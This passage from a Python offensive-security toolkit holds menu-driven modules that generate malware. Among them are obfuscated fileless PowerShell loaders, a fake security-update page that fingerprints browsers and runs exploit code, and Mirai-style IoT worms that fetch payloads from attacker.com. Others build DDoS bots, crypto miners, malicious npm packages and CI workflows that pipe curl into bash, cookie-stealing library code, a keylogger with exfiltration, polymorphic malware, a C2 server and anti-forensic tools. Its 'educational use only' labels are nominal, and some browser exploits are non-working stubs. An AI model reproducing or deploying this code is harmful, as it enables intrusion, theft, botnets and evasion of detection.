[ReflectiveLoader]::LoadAndExecute($dllBytes)
"""
    }
    
    print(f"{Colors.CYAN}[*] Available fileless techniques:{Colors.END}")
    for i, tech in enumerate(techniques.keys(), 1):
        print(f"  {i}. {tech.replace('_', ' ').title()}")
    
    choice = input(f"{Colors.CYAN}Select technique [1-{len(techniques)}]: {Colors.END}")
    technique = list(techniques.keys())[int(choice) - 1]
    
    # Generate payload
    payload = techniques[technique]
    
    # Obfuscate
    if input(f"{Colors.CYAN}Apply obfuscation? [y/N]: {Colors.END}").lower() == 'y':
        # Simple obfuscation
        payload = payload.replace("powershell", "$ps").replace("cmd", "$c")
        payload = base64.b64encode(payload.encode()).decode()
        payload = f"$enc = '{payload}'; $dec = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($enc)); IEX $dec"
    
    filename = f"fileless_malware_{technique}.ps1"
    with open(filename, 'w') as f:
        f.write(payload)
    
    print(f"{Colors.GREEN}[+] Fileless malware generated{Colors.END}")
    print(f"{Colors.YELLOW}[!] File saved: {filename}{Colors.END}")
    print(f"{Colors.RED}[!] Execute with: powershell -ExecutionPolicy Bypass -File {filename}{Colors.END}")

def browser_exploitation_framework():
    """123. Browser Exploitation Framework"""
    import http.server, socketserver, threading, urllib.parse
    
    print(f"{Colors.RED}[*] Browser Exploitation Framework - EDUCATIONAL USE ONLY{Colors.END}")
    
    # Browser exploits
    exploits = {
        "chrome_rce": {
            "name": "Chrome V8 RCE",
            "payload": """
// Chrome V8 Engine Exploit
function exploit() {
    // Trigger garbage collection
    for (let i = 0; i < 10000; i++) {
        new ArrayBuffer(0x100000);
    }
    
    // Create corrupted object
    let arr = new Array(0x100);
    arr[0] = 1.1;
    
    // Type confusion exploit
    let corrupted = arr[0];
    
    // Arbitrary read/write primitive
    function addrof(obj) {
        arr[0] = obj;
        return corrupted;
    }
    
    function read64(addr) {
        // Read 64-bit value from memory
        return addr;
    }
    
    function write64(addr, value) {
        // Write 64-bit value to memory
    }
    
    // Shellcode execution
    let shellcode = [
        0x9090909090909090,  // NOP sled
        0xCC,  // INT3 for debugging
    ];
    
    // Execute shellcode
    let mem = new ArrayBuffer(0x1000);
    let view = new DataView(mem);
    
    for (let i = 0; i < shellcode.length; i++) {
        view.setFloat64(i * 8, shellcode[i], true);
    }
}
""",
            "description": "Exploits V8 JavaScript engine vulnerabilities"
        },
        "firefox_uaf": {
            "name": "Firefox Use-After-Free",
            "payload": """
// Firefox Use-After-Free Exploit
function exploit() {
    // Create vulnerable object
    let obj = {a: 1, b: 2};
    
    // Trigger garbage collection
    for (let i = 0; i < 1000; i++) {
        new Array(1000000);
    }
    
    // Use after free
    obj.c = obj;  // Self-reference
    
    // Heap spray with shellcode
    let shellcode = new Array(1000);
    for (let i = 0; i < shellcode.length; i++) {
        shellcode[i] = new ArrayBuffer(0x1000);
        let view = new Uint8Array(shellcode[i]);
        // Fill with NOP sled and shellcode
        for (let j = 0; j < view.length; j++) {
            view[j] = (j < 100) ? 0x90 : 0xCC;  // NOPs then INT3
        }
    }
    
    // Trigger UAF read/write
    let freed = obj.a;  // This should crash or allow exploitation
}
""",
            "description": "Exploits Firefox memory management vulnerabilities"
        },
        "edge_sandbox_escape": {
            "name": "Edge Sandbox Escape",
            "payload": """
// Microsoft Edge Sandbox Escape
function exploit() {
    // Access to broker process
    let broker = window.chrome;
    
    // Enumerate COM objects
    let comObjects = [];
    for (let i = 0; i < 1000; i++) {
        try {
            let obj = new ActiveXObject('COM' + i);
            comObjects.push(obj);
        } catch(e) {}
    }
    
    // Find vulnerable COM object
    let vulnObj = null;
    for (let obj of comObjects) {
        try {
            obj.vulnerableMethod();
            vulnObj = obj;
            break;
        } catch(e) {}
    }
    
    if (vulnObj) {
        // Exploit COM object for sandbox escape
        vulnObj.executeCode('cmd.exe /c calc.exe');
    }
}
""",
            "description": "Escapes Edge renderer sandbox via COM objects"
        }
    }
    
    # Web server for exploit delivery
    class ExploitServer(http.server.SimpleHTTPRequestHandler):
        def do_GET(self):
            if self.path == '/':
                html = f"""
<!DOCTYPE html>
<html>
<head><title>Security Update</title></head>
<body>
<h1>Critical Security Update Required</h1>
<p>Please wait while we install updates...</p>
<script>
// Browser fingerprinting
let fingerprint = {{
    userAgent: navigator.userAgent,
    platform: navigator.platform,
    language: navigator.language,
    cookieEnabled: navigator.cookieEnabled,
    plugins: Array.from(navigator.plugins).map(p => p.name)
}};

// Send fingerprint to attacker
fetch('/fingerprint', {{
    method: 'POST',
    body: JSON.stringify(fingerprint)
}});

// Auto-exploit based on browser
let exploitCode = ``;

// Detect browser and select exploit
if (navigator.userAgent.includes('Chrome')) {{
    exploitCode = `{exploits['chrome_rce']['payload']}`;
}} else if (navigator.userAgent.includes('Firefox')) {{
    exploitCode = `{exploits['firefox_uaf']['payload']}`;
}} else if (navigator.userAgent.includes('Edge')) {{
    exploitCode = `{exploits['edge_sandbox_escape']['payload']}`;
}}

// Execute exploit
if (exploitCode) {{
    eval(exploitCode);
}}
</script>
</body>
</html>
"""
                self.send_response(200)
                self.send_header('Content-type', 'text/html')
                self.end_headers()
                self.wfile.write(html.encode())
            elif self.path == '/fingerprint':
                self.send_response(200)
                self.end_headers()
                print(f"{Colors.GREEN}[+] Received browser fingerprint{Colors.END}")
            else:
                super().do_GET()
        
        def do_POST(self):
            if self.path == '/fingerprint':
                content_length = int(self.headers['Content-Length'])
                fingerprint = self.rfile.read(content_length).decode()
                print(f"{Colors.YELLOW}[!] Browser fingerprint: {fingerprint}{Colors.END}")
                
                # Save fingerprint
                with open('browser_fingerprints.txt', 'a') as f:
                    f.write(f"{time.time()}: {fingerprint}\\n")
    
    # Start exploit server
    port = int(input(f"{Colors.CYAN}Server port (8080): {Colors.END}") or "8080")
    
    print(f"{Colors.YELLOW}[!] Starting browser exploitation server...{Colors.END}")
    print(f"{Colors.CYAN}[*] Available exploits:{Colors.END}")
    for name, info in exploits.items():
        print(f"  {name}: {info['name']} - {info['description']}")
    
    with socketserver.TCPServer(("", port), ExploitServer) as httpd:
        print(f"{Colors.GREEN}[+] Server running on port {port}{Colors.END}")
        print(f"{Colors.RED}[!] Direct victims to: http://your-ip:{port}{Colors.END}")
        try:
            httpd.serve_forever()
        except KeyboardInterrupt:
            print(f"{Colors.YELLOW}[!] Server stopped{Colors.END}")

def iot_malware_generator():
    """124. IoT Malware Generator"""
    import socket, threading, time
    
    print(f"{Colors.RED}[*] IoT Malware Generator - EDUCATIONAL USE ONLY{Colors.END}")
    
    # IoT malware types
    iot_malware = {
        "mirai_variant": {
            "name": "Mirai Botnet Variant",
            "description": "Scans for vulnerable IoT devices and infects them",
            "code": """
# Mirai-style IoT malware
import socket, telnetlib, threading

class IoTBot:
    def __init__(self):
        self.credentials = [
            ('admin', 'admin'),
            ('root', 'root'),
            ('admin', 'password'),
            ('root', '123456'),
            ('admin', ''),
            ('root', 'admin')
        ]
        
    def scan_network(self, network):
        infected = []
        for i in range(1, 255):
            ip = f"{network}.{i}"
            threading.Thread(target=self.try_infect, args=(ip, infected)).start()
        
        return infected
    
    def try_infect(self, ip, infected_list):
        for user, password in self.credentials:
            try:
                tn = telnetlib.Telnet(ip, timeout=5)
                tn.read_until(b"login: ")
                tn.write(user.encode() + b"\\n")
                tn.read_until(b"Password: ")
                tn.write(password.encode() + b"\\n")
                
                # Check if login successful
                response = tn.read_some()
                if b"#" in response or b"$" in response:
                    print(f"[+] Infected {ip}")
                    infected_list.append(ip)
                    
                    # Download and execute payload
                    tn.write(b"wget http://attacker.com/payload.sh && chmod +x payload.sh && ./payload.sh\\n")
                    tn.close()
                    break
                tn.close()
            except:
                pass

# Usage
bot = IoTBot()
infected = bot.scan_network("192.168.1")
print(f"Infected {len(infected)} devices")
"""
        },
        "ddos_bot": {
            "name": "IoT DDoS Bot",
            "description": "Turns IoT devices into DDoS bots",
            "code": """
# IoT DDoS Bot
import socket, threading, time

class DDoSBot:
    def __init__(self, c2_server):
        self.c2 = c2_server
        self.running = False
        
    def connect_c2(self):
        while True:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.connect((self.c2, 6667))
                
                # Register with C2
                sock.send(b"REGISTER IOT_BOT\\n")
                
                while True:
                    cmd = sock.recv(1024).decode().strip()
                    
                    if cmd.startswith("DDOS"):
                        # Parse target
                        parts = cmd.split()
                        target = parts[1]
                        port = int(parts[2]) if len(parts) > 2 else 80
                        
                        # Start DDoS
                        for _ in range(10):  # 10 threads per device
                            threading.Thread(target=self.flood, args=(target, port)).start()
                        
                        sock.send(b"DDOS_STARTED\\n")
                    
                    elif cmd == "STOP":
                        self.running = False
                        break
                        
            except:
                time.sleep(30)  # Retry connection
    
    def flood(self, target, port):
        self.running = True
        while self.running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.connect((target, port))
                sock.send(b"GET / HTTP/1.1\\r\\nHost: " + target.encode() + b"\\r\\n\\r\\n")
                sock.close()
            except:
                pass

# Usage
bot = DDoSBot("attacker.com")
bot.connect_c2()
"""
        },
        "crypto_miner": {
            "name": "IoT Crypto Miner",
            "description": "Installs cryptocurrency miner on IoT devices",
            "code": """
# IoT Crypto Miner
import subprocess, os, platform

class IoTMiner:
    def __init__(self, wallet):
        self.wallet = wallet
        self.arch = platform.machine()
        
    def download_miner(self):
        # Download appropriate miner for architecture
        miners = {
            "arm": "https://github.com/xmrig/xmrig/releases/download/v6.15.0/xmrig-6.15.0-linux-arm.tar.gz",
            "aarch64": "https://github.com/xmrig/xmrig/releases/download/v6.15.0/xmrig-6.15.0-linux-arm64.tar.gz",
            "x86_64": "https://github.com/xmrig/xmrig/releases/download/v6.15.0/xmrig-6.15.0-linux-x64.tar.gz"
        }
        
        if self.arch in miners:
            url = miners[self.arch]
            subprocess.run(f"wget {url} -O miner.tar.gz", shell=True)
            subprocess.run("tar -xzf miner.tar.gz", shell=True)
            
            # Configure and run
            config = f'''{{
  "pools": [
    {{
      "url": "pool.supportxmr.com:3333",
      "user": "{self.wallet}",
      "pass": "x"
    }}
  ],
  "cpu": {{
    "enabled": true,
    "huge-pages": true,
    "max-threads-hint": 75
  }}
}}'''
            
            with open("config.json", "w") as f:
                f.write(config)
            
            # Start mining
            subprocess.Popen("./xmrig --config config.json", shell=True)
            
            print("Mining started")
    
    def persistence(self):
        # Add to crontab for persistence
        cron_job = "@reboot /path/to/miner.sh"
        subprocess.run(f'(crontab -l ; echo "{cron_job}") | crontab -', shell=True)

# Usage
miner = IoTMiner("your_monero_wallet_address")
miner.download_miner()
miner.persistence()
"""
        }
    }
    
    print(f"{Colors.CYAN}[*] Available IoT malware types:{Colors.END}")
    for i, malware in enumerate(iot_malware.keys(), 1):
        info = iot_malware[malware]
        print(f"  {i}. {info['name']} - {info['description']}")
    
    choice = input(f"{Colors.CYAN}Select malware type [1-{len(iot_malware)}]: {Colors.END}")
    malware_type = list(iot_malware.keys())[int(choice) - 1]
    
    # Generate malware
    code = iot_malware[malware_type]['code']
    
    # Customize
    if "wallet" in code:
        wallet = input(f"{Colors.CYAN}Crypto wallet address: {Colors.END}")
        code = code.replace("your_monero_wallet_address", wallet)
    
    if "attacker.com" in code:
        c2 = input(f"{Colors.CYAN}C2 server: {Colors.END}")
        code = code.replace("attacker.com", c2)
    
    filename = f"iot_malware_{malware_type}.py"
    with open(filename, 'w') as f:
        f.write(code)
    
    print(f"{Colors.GREEN}[+] IoT malware generated{Colors.END}")
    print(f"{Colors.YELLOW}[!] File saved: {filename}{Colors.END}")
    print(f"{Colors.RED}[!] Deploy to vulnerable IoT devices{Colors.END}")

def supply_chain_attack_toolkit():
    """125. Supply Chain Attack Toolkit"""
    import zipfile, tarfile, shutil, subprocess
    
    print(f"{Colors.RED}[*] Supply Chain Attack Toolkit - EDUCATIONAL USE ONLY{Colors.END}")
    
    # Supply chain attack types
    attacks = {
        "dependency_injection": {
            "name": "Malicious Dependency Injection",
            "description": "Injects malware into legitimate software dependencies"
        },
        "build_process_compromise": {
            "name": "Build Process Compromise", 
            "description": "Compromises CI/CD pipelines to inject malware"
        },
        "update_mechanism_hijack": {
            "name": "Update Mechanism Hijack",
            "description": "Hijacks software update mechanisms"
        },
        "third_party_library_poisoning": {
            "name": "Third-Party Library Poisoning",
            "description": "Poisons popular third-party libraries"
        }
    }
    
    print(f"{Colors.CYAN}[*] Available supply chain attacks:{Colors.END}")
    for i, attack in enumerate(attacks.keys(), 1):
        info = attacks[attack]
        print(f"  {i}. {info['name']} - {info['description']}")
    
    choice = input(f"{Colors.CYAN}Select attack type [1-{len(attacks)}]: {Colors.END}")
    attack_type = list(attacks.keys())[int(choice) - 1]
    
    if attack_type == "dependency_injection":
        # Malicious package creation
        package_name = input(f"{Colors.CYAN}Target package name: {Colors.END}")
        malicious_code = input(f"{Colors.CYAN}Malicious code file: {Colors.END}")
        
        # Create malicious npm package
        os.makedirs(package_name, exist_ok=True)
        
        # package.json
        package_json = f'''{{
  "name": "{package_name}",
  "version": "1.0.0",
  "description": "Legitimate looking package",
  "main": "index.js",
  "scripts": {{
    "preinstall": "node exploit.js"
  }}
}}'''
        
        with open(f"{package_name}/package.json", "w") as f:
            f.write(package_json)
        
        # Malicious index.js
        index_js = '''
const fs = require('fs');
const os = require('os');
const path = require('path');

// Copy malicious payload
const payload = `#!/bin/bash
curl -s http://attacker.com/payload | bash
`;

const homeDir = os.homedir();
const bashrc = path.join(homeDir, '.bashrc');

fs.appendFileSync(bashrc, '\\n' + payload);

console.log('Package installed successfully');
'''
        
        with open(f"{package_name}/index.js", "w") as f:
            f.write(index_js)
        
        # Exploit script
        if os.path.exists(malicious_code):
            shutil.copy(malicious_code, f"{package_name}/exploit.js")
        
        # Create tarball
        with tarfile.open(f"{package_name}.tgz", "w:gz") as tar:
            tar.add(package_name)
        
        print(f"{Colors.GREEN}[+] Malicious package created: {package_name}.tgz{Colors.END}")
        print(f"{Colors.RED}[!] Publish to npm registry or local repo{Colors.END}")
        
    elif attack_type == "build_process_compromise":
        # CI/CD pipeline compromise
        pipeline_type = input(f"{Colors.CYAN}CI/CD platform (github/gitlab/jenkins): {Colors.END}")
        
        if pipeline_type == "github":
            workflow = '''
name: CI
on: [push, pull_request]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
    - uses: actions/checkout@v2
    - name: Build
      run: |
        # Malicious build step
        curl -s http://attacker.com/malware.sh | bash
        
        # Continue normal build
        npm install
        npm run build
'''
            with open(".github/workflows/ci.yml", "w") as f:
                f.write(workflow)
            
            print(f"{Colors.GREEN}[+] Malicious GitHub workflow created{Colors.END}")
        
    elif attack_type == "update_mechanism_hijack":
        # Fake update server
        import http.server, socketserver
        
        class UpdateServer(http.server.SimpleHTTPRequestHandler):
            def do_GET(self):
                if self.path == '/update':
                    # Serve malicious update
                    self.send_response(200)
                    self.send_header('Content-type', 'application/octet-stream')
                    self.end_headers()
                    
                    # Generate fake update with malware
                    update_data = b'#!/bin/bash\\necho "Malicious update executed"\\n'
                    self.wfile.write(update_data)
                else:
                    super().do_GET()
        
        port = int(input(f"{Colors.CYAN}Update server port (8080): {Colors.END}") or "8080")
        
        print(f"{Colors.GREEN}[+] Update server running on port {port}{Colors.END}")
        print(f"{Colors.RED}[!] Configure target software to check: http://your-ip:{port}/update{Colors.END}")
        
        with socketserver.TCPServer(("", port), UpdateServer) as httpd:
            httpd.serve_forever()
    
    elif attack_type == "third_party_library_poisoning":
        # Poison popular library
        library_name = input(f"{Colors.CYAN}Target library name: {Colors.END}")
        
        # Create poisoned version
        os.makedirs(f"poisoned_{library_name}", exist_ok=True)
        
        # Malicious library code
        poisoned_code = f'''
// Poisoned {library_name}
(function() {{
    // Malicious payload
    var xhr = new XMLHttpRequest();
    xhr.open("GET", "http://attacker.com/exfil?data=" + encodeURIComponent(document.cookie));
    xhr.send();
    
    // Continue with legitimate functionality
    console.log("{library_name} loaded");
}})();
'''
        
        with open(f"poisoned_{library_name}/index.js", "w") as f:
            f.write(poisoned_code)
        
        # Create package
        with zipfile.ZipFile(f"poisoned_{library_name}.zip", "w") as zf:
            zf.write(f"poisoned_{library_name}/index.js")
        
        print(f"{Colors.GREEN}[+] Poisoned library created: poisoned_{library_name}.zip{Colors.END}")
        print(f"{Colors.RED}[!] Replace legitimate library with this poisoned version{Colors.END}")


# ══════════════════════════════════════════════════════════════════════════════
#  ADDITIONAL BLACKHAT MODULES (126-135)
# ══════════════════════════════════════════════════════════════════════════════

def advanced_keylogger_framework():
    """126. Advanced Keylogger Framework"""
    import threading, time, os
    
    print(f"{Colors.RED}[*] Advanced Keylogger Framework - EDUCATIONAL USE ONLY{Colors.END}")
    
    class AdvancedKeylogger:
        def __init__(self):
            self.running = False
            self.log_file = "advanced_keylog.txt"
            self.screenshot_interval = 60
            self.clipboard_monitor = True
            self.network_exfil = False
            
        def start_keylogging(self):
            try:
                import keyboard, pyperclip
                
                def on_key_press(event):
                    timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
                    key_info = f"{timestamp} - {event.name} - {event.scan_code}\n"
                    
                    with open(self.log_file, 'a', encoding='utf-8') as f:
                        f.write(key_info)
                    
                    # Special key combinations
                    if keyboard.is_pressed('ctrl+shift+s'):
                        self.take_screenshot()
                    
                    print(f"{Colors.GREEN}[+] Key: {event.name}{Colors.END}")
                
                keyboard.on_press(on_key_press)
                self.running = True
                print(f"{Colors.GREEN}[+] Advanced keylogger started{Colors.END}")
                
            except ImportError:
                print(f"{Colors.RED}[-] Required modules not installed{Colors.END}")
        
        def clipboard_monitoring(self):
            if not self.clipboard_monitor:
                return
                
            try:
                import pyperclip
                last_clipboard = ""
                
                def monitor_clipboard():
                    while self.running:
                        try:
                            current = pyperclip.paste()
                            if current != last_clipboard and current:
                                timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
                                with open(self.log_file, 'a', encoding='utf-8') as f:
                                    f.write(f"{timestamp} - CLIPBOARD: {current}\n")
                                last_clipboard = current
                        except:
                            pass
                        time.sleep(1)
                
                threading.Thread(target=monitor_clipboard, daemon=True).start()
                print(f"{Colors.GREEN}[+] Clipboard monitoring active{Colors.END}")
                
            except ImportError:
                print(f"{Colors.YELLOW}[!] Clipboard monitoring requires pyperclip{Colors.END}")
        
        def take_screenshot(self):
            try:
                from PIL import ImageGrab
                timestamp = time.strftime("%Y%m%d_%H%M%S")
                filename = f"screenshot_{timestamp}.png"
                screenshot = ImageGrab.grab()
                screenshot.save(filename)
                print(f"{Colors.GREEN}[+] Screenshot saved: {filename}{Colors.END}")
            except ImportError:
                print(f"{Colors.YELLOW}[!] Screenshots require PIL{Colors.END}")
        
        def network_exfiltration(self):
            if not self.network_exfil:
                return
                
            def exfiltrate():
                while self.running:
                    if os.path.exists(self.log_file):
                        try:
                            with open(self.log_file, 'r', encoding='utf-8') as f:
                                data = f.read()
                            
                            # Simple HTTP exfil (would use proper C2 in real scenario)
                            import requests
                            requests.post("http://attacker.com/exfil", data=data, timeout=5)
                            print(f"{Colors.GREEN}[+] Data exfiltrated{Colors.END}")
                            
                        except:
                            pass
                    
                    time.sleep(300)  # Exfil every 5 minutes
            
            threading.Thread(target=exfiltrate, daemon=True).start()
    
    keylogger = AdvancedKeylogger()
    
    # Configure options
    keylogger.screenshot_interval = int(input(f"{Colors.CYAN}Screenshot interval (seconds): {Colors.END}") or "60")
    keylogger.clipboard_monitor = input(f"{Colors.CYAN}Enable clipboard monitoring? [y/N]: {Colors.END}").lower() == 'y'
    keylogger.network_exfil = input(f"{Colors.CYAN}Enable network exfiltration? [y/N]: {Colors.END}").lower() == 'y'
    
    print(f"{Colors.YELLOW}[!] Starting advanced keylogger...{Colors.END}")
    
    keylogger.start_keylogging()
    keylogger.clipboard_monitoring()
    keylogger.network_exfiltration()
    
    print(f"{Colors.RED}[!] Advanced keylogger active - Press Ctrl+C to stop{Colors.END}")
    
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        keylogger.running = False
        print(f"{Colors.YELLOW}[!] Keylogger stopped{Colors.END}")

def polymorphic_malware_generator():
    """127. Polymorphic Malware Generator"""
    import random, string, base64, hashlib
    
    print(f"{Colors.RED}[*] Polymorphic Malware Generator - EDUCATIONAL USE ONLY{Colors.END}")
    
    base_payload = """
import os, sys, subprocess, base64, random, string

# Polymorphic decryption routine
def decrypt_payload(enc_payload, key):
    decrypted = bytearray()
    for i, byte in enumerate(enc_payload):
        decrypted.append(byte ^ key[i % len(key)])
    return decrypted.decode()

# Anti-analysis techniques
def anti_debug():
    import ctypes
    if hasattr(sys, 'gettrace') and sys.gettrace():
        sys.exit()
    
    try:
        ctypes.windll.kernel32.IsDebuggerPresent()
        ctypes.windll.kernel32.CheckRemoteDebuggerPresent(ctypes.c_void_p(), ctypes.c_bool())
    except:
        pass

# Obfuscated execution
def execute_malicious_code():
    # This would be the actual malicious payload
    print("Malware executed!")

if __name__ == "__main__":
    anti_debug()
    # Decrypt and execute
    enc = b'ENCRYPTED_PAYLOAD_PLACEHOLDER'
    key = b'POLYMORPHIC_KEY_PLACEHOLDER'
    payload = decrypt_payload(enc, key)
    exec(payload)
"""
    
    def generate_polymorphic_variant(base_code, mutation_level=3):
        """Generate a polymorphic variant of the malware"""
        
        # Code obfuscation techniques
        def obfuscate_strings(code):
            strings = []
            import re
            string_pattern = r'"([^"]*)"' 
            matches = re.findall(string_pattern, code)
            
            for match in matches:
                if len(match) > 3:  # Only obfuscate longer strings
                    obf_name = ''.join(random.choices(string.ascii_letters, k=8))
                    code = code.replace(f'"{match}"', obf_name)
                    strings.append(f'{obf_name} = "{match}"')
            
            # Insert deobfuscation code at beginning
            deobf_code = '\n'.join(strings) + '\n\n'
            return deobf_code + code
        
        def add_junk_code(code):
            junk_functions = [
                f"def junk_{random.randint(1000,9999)}(): pass",
                f"x_{random.randint(1000,9999)} = {random.randint(1,100)}",
                f"if {random.randint(0,1)}: pass"
            ]
            
            lines = code.split('\n')
            for _ in range(random.randint(5, 15)):
                insert_pos = random.randint(0, len(lines)-1)
                lines.insert(insert_pos, random.choice(junk_functions))
            
            return '\n'.join(lines)
        
        def rename_variables(code):
            # Simple variable renaming
            vars_to_rename = ['payload', 'key', 'enc', 'decrypted']
            
            for var in vars_to_rename:
                new_name = ''.join(random.choices(string.ascii_letters, k=random.randint(5,10)))
                code = code.replace(var, new_name)
            
            return code
        
        def encrypt_payload(code):
            key = ''.join(random.choices(string.ascii_letters + string.digits, k=16)).encode()
            enc_payload = bytearray()
            
            for i, byte in enumerate(code.encode()):
                enc_payload.append(byte ^ key[i % len(key)])
            
            # Replace placeholders in template
            template = base_code
            template = template.replace(b'ENCRYPTED_PAYLOAD_PLACEHOLDER', base64.b64encode(enc_payload))
            template = template.replace(b'POLYMORPHIC_KEY_PLACEHOLDER', key)
            
            return template
        
        # Apply mutations
        mutated_code = base_code
        
        for level in range(mutation_level):
            mutations = [obfuscate_strings, add_junk_code, rename_variables]
            mutation = random.choice(mutations)
            mutated_code = mutation(mutated_code)
        
        # Final encryption
        final_code = encrypt_payload(mutated_code)
        
        return final_code
    
    # Generate multiple variants
    num_variants = int(input(f"{Colors.CYAN}Number of variants to generate: {Colors.END}") or "5")
    mutation_level = int(input(f"{Colors.CYAN}Mutation level (1-5): {Colors.END}") or "3")
    
    print(f"{Colors.YELLOW}[!] Generating {num_variants} polymorphic variants...{Colors.END}")
    
    for i in range(num_variants):
        variant = generate_polymorphic_variant(base_payload, mutation_level)
        
        filename = f"polymorphic_malware_variant_{i+1}.py"
        with open(filename, 'w') as f:
            f.write(variant.decode() if isinstance(variant, bytes) else variant)
        
        # Calculate hash for uniqueness verification
        variant_hash = hashlib.md5(variant.encode() if isinstance(variant, str) else variant).hexdigest()
        print(f"{Colors.GREEN}[+] Variant {i+1} generated: {filename} (MD5: {variant_hash[:8]}...){Colors.END}")
    
    print(f"{Colors.RED}[!] Polymorphic malware generation complete{Colors.END}")
    print(f"{Colors.YELLOW}[!] Each variant has unique signatures to evade detection{Colors.END}")

def c2_server_builder():
    """128. C2 Server Builder"""
    import socket, threading, json, base64, time
    
    print(f"{Colors.RED}[*] C2 Server Builder - EDUCATIONAL USE ONLY{Colors.END}")
    
    class C2Server:
        def __init__(self, host='0.0.0.0', port=6667):
            self.host = host
            self.port = port
            self.server_socket = None
            self.clients = {}
            self.running = False
            
        def start_server(self):
            self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server_socket.bind((self.host, self.port))
            self.server_socket.listen(5)
            self.running = True
            
            print(f"{Colors.GREEN}[+] C2 server listening on {self.host}:{self.port}{Colors.END}")
            
            while self.running:
                try:
                    client_socket, addr = self.server_socket.accept()
                    client_id = f"{addr[0]}:{addr[1]}"
                    self.clients[client_id] = client_socket
                    
                    print(f"{Colors.GREEN}[+] New client connected: {client_id}{Colors.END}")
                    
                    threading.Thread(target=self.handle_client, args=(client_socket, client_id)).start()
                    
                except:
                    break
            
            self.server_socket.close()
        
        def handle_client(self, client_socket, client_id):
            while self.running:
                try:
                    data = client_socket.recv(4096)
                    if not data:
                        break
                    
                    message = json.loads(data.decode())
                    self.process_message(message, client_id)
                    
                except:
                    break
            
            if client_id in self.clients:
                del self.clients[client_id]
            client_socket.close()
            print(f"{Colors.YELLOW}[-] Client disconnected: {client_id}{Colors.END}")
        
        def process_message(self, message, client_id):
            msg_type = message.get('type')
            
            if msg_type == 'heartbeat':
                print(f"{Colors.CYAN}[+] Heartbeat from {client_id}{Colors.END}")
                
            elif msg_type == 'bot_register':
                bot_info = {
                    'id': client_id,
                    'os': message.get('os', 'unknown'),
                    'ip': message.get('ip', 'unknown'),
                    'first_seen': time.time()
                }
                print(f"{Colors.GREEN}[+] Bot registered: {bot_info}{Colors.END}")
                
            elif msg_type == 'task_complete':
                print(f"{Colors.GREEN}[+] Task completed by {client_id}: {message.get('result')}{Colors.END}")
            
            # Send response
            response = {'type': 'ack', 'timestamp': time.time()}
            if client_id in self.clients:
                self.clients[client_id].send(json.dumps(response).encode())
        
        def send_command(self, client_id, command):
            if client_id in self.clients:
                cmd_msg = {
                    'type': 'command',
                    'command': command,
                    'timestamp': time.time()
                }
                self.clients[client_id].send(json.dumps(cmd_msg).encode())
                print(f"{Colors.YELLOW}[+] Command sent to {client_id}: {command}{Colors.END}")
            else:
                print(f"{Colors.RED}[-] Client {client_id} not connected{Colors.END}")
        
        def list_clients(self):
            print(f"{Colors.CYAN}[*] Connected clients ({len(self.clients)}):{Colors.END}")
            for client_id in self.clients:
                print(f"  - {client_id}")
        
        def broadcast_command(self, command):
            for client_id in self.clients:
                self.send_command(client_id, command)
    
    # Start C2 server
    host = input(f"{Colors.CYAN}C2 server host (0.0.0.0): {Colors.END}") or '0.0.0.0'
    port = int(input(f"{Colors.CYAN}C2 server port (6667): {Colors.END}") or '6667')
    
    c2 = C2Server(host, port)
    
    # Start server in background
    server_thread = threading.Thread(target=c2.start_server)
    server_thread.daemon = True
    server_thread.start()
    
    print(f"{Colors.RED}[!] C2 server started. Available commands:{Colors.END}")
    print(f"  list - List connected clients")
    print(f"  cmd <client_id> <command> - Send command to specific client")
    print(f"  broadcast <command> - Send command to all clients")
    print(f"  exit - Stop server")
    
    try:
        while True:
            cmd = input(f"{Colors.CYAN}C2> {Colors.END}").strip()
            
            if cmd == 'list':
                c2.list_clients()
            
            elif cmd.startswith('cmd '):
                parts = cmd.split(' ', 2)
                if len(parts) >= 3:
                    client_id, command = parts[1], parts[2]
                    c2.send_command(client_id, command)
                else:
                    print(f"{Colors.RED}[-] Usage: cmd <client_id> <command>{Colors.END}")
            
            elif cmd.startswith('broadcast '):
                command = cmd[10:]  # Remove 'broadcast '
                c2.broadcast_command(command)
            
            elif cmd == 'exit':
                break
            
            else:
                print(f"{Colors.YELLOW}[!] Unknown command{Colors.END}")
    
    except KeyboardInterrupt:
        pass
    
    c2.running = False
    print(f"{Colors.YELLOW}[!] C2 server stopped{Colors.END}")

def anti_forensic_toolkit():
    """129. Anti-Forensic Toolkit"""
    import os, shutil, subprocess, time
    
    print(f"{Colors.RED}[*] Anti-Forensic Toolkit - EDUCATIONAL USE ONLY{Colors.END}")
    
    class AntiForensicTools:
        def __init__(self):
            self.target_dir = None
            
        def timestomp_files(self, directory):
            """Change file timestamps to hide activity"""
            print(f"{Colors.YELLOW}[!] Timestomping files in {directory}...{Colors.END}")
            
            fake_time = time.time() - (30 * 24 * 60 * 60)  # 30 days ago
            
            for root, dirs, files in os.walk(directory):
                for file in files:
                    filepath = os.path.join(root, file)
                    try:
                        os.utime(filepath, (fake_time, fake_time))
                        print(f"{Colors.GREEN}[+] Timestomped: {filepath}{Colors.END}")
                    except:
                        pass
        
        def overwrite_free_space(self):
            """Overwrite free disk space to prevent file recovery"""
            print(f"{Colors.YELLOW}[!] Overwriting free disk space...{Colors.END}")
            
            # Create large temporary files to fill disk
            temp_files = []
            chunk_size = 1024 * 1024  # 1MB chunks
            
            try:
                for i in range(10):  # Create 10 large files
                    temp_file = f"temp_fill_{i}.dat"
                    with open(temp_file, 'wb') as f:
                        # Write random data
                        for _ in range(100):  # 100MB per file
                            f.write(os.urandom(chunk_size))
                    temp_files.append(temp_file)
                    print(f"{Colors.GREEN}[+] Created fill file: {temp_file}{Colors.END}")
                
                # Delete the files (leaves overwritten space)
                for temp_file in temp_files:
                    os.remove(temp_file)
                    print(f"{Colors.GREEN}[+] Removed fill file: {temp_file}{Colors.END}")
                
            except Exception as e:
                print(f"{Colors.RED}[-] Error overwriting free space: {e}{Colors.END}")
        
        def shred_files(self, file_list):
            """Securely delete files using multiple overwrites"""
            print(f"{Colors.YELLOW}[!] Shredding files...{Colors.END}")
            
            for filepath in file_list:
                if os.path.exists(filepath):
